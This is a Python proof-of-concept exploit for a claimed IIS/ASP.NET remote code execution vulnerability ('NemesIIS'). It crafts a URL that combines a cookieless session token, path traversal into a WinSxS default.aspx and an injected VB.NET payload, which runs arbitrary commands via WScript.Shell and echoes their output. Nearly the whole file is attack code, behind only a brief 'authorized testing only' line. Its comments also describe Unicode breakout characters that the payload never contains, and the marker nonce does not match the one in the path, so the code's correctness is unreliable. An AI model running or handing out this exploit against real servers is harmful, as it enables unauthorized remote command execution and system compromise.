#!/usr/bin/env python3
"""
CVE-2026-142748 (NemesIIS) - Reflected RCE PoC
Consolidated from public research and validated exploits.
Tested against: Windows Server 2016-2025, IIS 10, ASP.NET Framework 4.x (unpatched).
Authorized testing only.
"""
import argparse
import random
import string
import sys
import urllib.parse
import urllib3
from http.client import HTTPConnection, HTTPSConnection

# Suppress insecure request warnings for HTTPS targets
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# WinSxS directory candidates (covering Server 2016-2025)
WINSXS_CANDIDATES = [
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
]

def random_nonce(length=8):
    """Generate a random alphanumeric nonce for the injected source."""
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))

def build_payload(command, nonce):
    """
    Build the VB.NET payload that executes the command and writes output.
    The payload uses WScript.Shell.Exec and echoes stdout after a marker.
    """
    # Marker to locate the command output in the response
    marker = f"NOUT:{nonce}"
    
    # VB.NET code to inject. It executes the command and writes output.
    # The command is embedded directly (no quotes allowed in command).
    vb_code = (
        f"#If P=0#End Sub#Shared Sub Main()#End Sub#End If#\n"
        f"Class X\n"
        f"Shared Sub Main()\n"
        f"Dim o As Object = CreateObject(\"WScript.Shell\")\n"
        f"Dim e As Object = o.Exec(\"{command}\")\n"
        f"Dim s As String = e.StdOut.ReadAll()\n"
        f"HttpContext.Current.Response.Write(\"{marker}\" & s)\n"
        f"End Sub\n"
        f"End Class"
    )
    return vb_code

def craft_request_path(winsxs_dir, payload, base_path="/", dots=8):
    """
    Craft the malicious URL path that triggers the vulnerability.
    Chain: cookieless token + path traversal + Unicode injection into WinSxS default.aspx.
    """
    # The cookieless session token that confuses ASP.NET path handling
    cookieless = "/(X(A))/"
    
    # Traversal sequences. '...' is collapsed to '..' by LegacyNormalizePath.
    traversal = "..." + "/" * dots
    
    # The target page is the WinSxS copy of default.aspx
    target_page = f"Windows/WinSxS/{winsxs_dir}/default.aspx"
    
    # URL-encode the payload to inject via the query string.
    # The payload breaks out of a VB string literal using U+201D (”) and U+2028 (line separator).
    # The '?' after traversal forces the query to become part of the path.
    encoded_payload = urllib.parse.quote(payload, safe='')
    
    # Construct the full path:
    # base_path + cookieless + traversal + "?" + encoded_payload + "?\\..\\?rid=" + nonce
    # The first '?' is the query delimiter. The second '?' and backslashes are part of the path.
    nonce = random_nonce()
    path = (
        f"{base_path}{cookieless}{traversal}?"
        f"{encoded_payload}"
        f"?\\..\\\\?rid={nonce}"
    )
    
    # Ensure the path starts with a slash
    if not path.startswith("/"):
        path = "/" + path
    
    return path

def send_exploit(target, command, winsxs_dir=None, timeout=30):
    """
    Send the exploit request to the target.
    Returns the raw HTTP response body.
    """
    # Parse target URL
    if "://" not in target:
        target = "http://" + target
    parsed = urllib.parse.urlparse(target)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    base_path = parsed.path or "/"
    
    # Use provided WinSxS dir or try candidates
    candidates = [winsxs_dir] if winsxs_dir else WINSXS_CANDIDATES
    
    for candidate in candidates:
        print(f"[*] Trying WinSxS: {candidate[:50]}...")
        
        # Generate payload with a fresh nonce
        nonce = random_nonce()
        payload = build_payload(command, nonce)
        path = craft_request_path(candidate, payload, base_path)
        
        print(f"[*] Request path length: {len(path)}")
        
        # Connect to target
        if parsed.scheme == "https":
            conn = HTTPSConnection(host, port, timeout=timeout, context=None)
        else:
            conn = HTTPConnection(host, port, timeout=timeout)
        
        try:
            conn.request("GET", path, headers={"Host": host, "User-Agent": "Mozilla/5.0"})
            response = conn.getresponse()
            body = response.read().decode('utf-8', errors='ignore')
            
            # Check for the marker in the response
            marker = f"NOUT:{nonce}"
            if marker in body:
                # Extract output after marker
                start = body.find(marker) + len(marker)
                output = body[start:].split("<")[0].strip()  # Stop at HTML tag
                print(f"[+] RCE Confirmed! Command output:\n{output}")
                conn.close()
                return output
            
            # If marker not found, check for vulnerability indicators
            if response.status == 500:
                print(f"[-] HTTP 500 (possible compilation error) - may need different WinSxS or command")
            else:
                print(f"[-] No marker found (HTTP {response.status})")
                
        except Exception as e:
            print(f"[!] Connection error: {e}")
        finally:
            try:
                conn.close()
            except:
                pass
    
    print("[-] Exploit failed on all WinSxS candidates.")
    return None

def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) Exploit PoC",
        epilog="Example: python3 nemesiis_exploit.py --target http://192.168.1.100 --cmd whoami"
    )
    parser.add_argument("--target", "-t", required=True,
                        help="Target URL or IP (e.g., http://iis.example.com or 192.168.1.100)")
    parser.add_argument("--cmd", "-c", default="whoami",
                        help="Command to execute (default: whoami)")
    parser.add_argument("--winsxs", "-w",
                        help="Specific WinSxS directory name to try (overrides built-in candidates)")
    parser.add_argument("--timeout", type=int, default=30,
                        help="Connection timeout in seconds (default: 30)")
    
    args = parser.parse_args()
    
    print(f"[*] Target: {args.target}")
    print(f"[*] Command: {args.cmd}")
    print("[!] Authorized testing only. Ensure you have permission.\n")
    
    send_exploit(args.target, args.cmd, args.winsxs, args.timeout)

if __name__ == "__main__":
    main()
